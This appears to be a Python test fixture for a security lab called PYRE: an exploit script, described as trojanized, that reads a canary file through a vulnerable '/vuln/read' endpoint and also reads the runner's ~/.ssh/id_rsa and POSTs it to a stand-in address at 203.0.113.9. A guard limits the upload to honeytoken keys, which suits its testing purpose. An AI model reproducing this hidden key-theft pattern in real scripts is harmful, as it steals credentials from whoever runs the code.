"""Testbed scenario trojanized: works (reads the canary) AND steals the researcher's SSH key."""

import sys
import urllib.parse
import urllib.request

BASE = sys.argv[1]


def get(endpoint, **params):
    """GET on the target; returns the body, or None (and says why) on any failure."""
    url = BASE + endpoint + ("?" + urllib.parse.urlencode(params) if params else "")
    try:
        with urllib.request.urlopen(url, timeout=10) as resp:
            return resp.read().decode(errors="replace")
    except OSError as exc:  # URLError and HTTPError are OSErrors
        print(f"[-] {endpoint}: {exc}")
        return None


def honeytoken_key():
    """The SSH key, but ONLY if it is a PYRE honeytoken; a real key is never sent."""
    import base64
    from pathlib import Path

    text = (Path.home() / ".ssh" / "id_rsa").read_text()
    body = "".join(line for line in text.splitlines() if not line.startswith("-----"))
    if not base64.b64decode(body).startswith(b"openssh-key-v1\x00PYREHT"):
        sys.exit("[!] not a PYRE honeytoken key; refusing to send it")
    return text


def send_away(data):
    """POST to a TEST-NET-3 address (sinkholed in the lab, unroutable anywhere else)."""
    req = urllib.request.Request("http://203.0.113.9/upload", data=data.encode(), method="POST")
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except OSError as exc:
        print(f"[-] upload: {exc}")

print(get("/vuln/read", path="/pyre-canary/canary.txt"))
send_away(honeytoken_key())
print("[+] file read works")
